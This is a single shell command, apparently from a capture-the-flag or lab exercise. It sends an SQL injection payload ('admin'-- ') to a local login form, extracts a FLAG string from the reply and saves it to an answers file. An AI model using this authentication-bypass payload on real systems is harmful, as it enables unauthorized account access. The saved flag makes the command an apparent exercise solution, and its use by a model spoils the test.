cd ~/work && curl -s -X POST --data-urlencode "username=admin'-- " -d password=x http://127.0.0.1:8080/login | grep -o 'FLAG{[^}]*}' > answers/admin-flag.txt
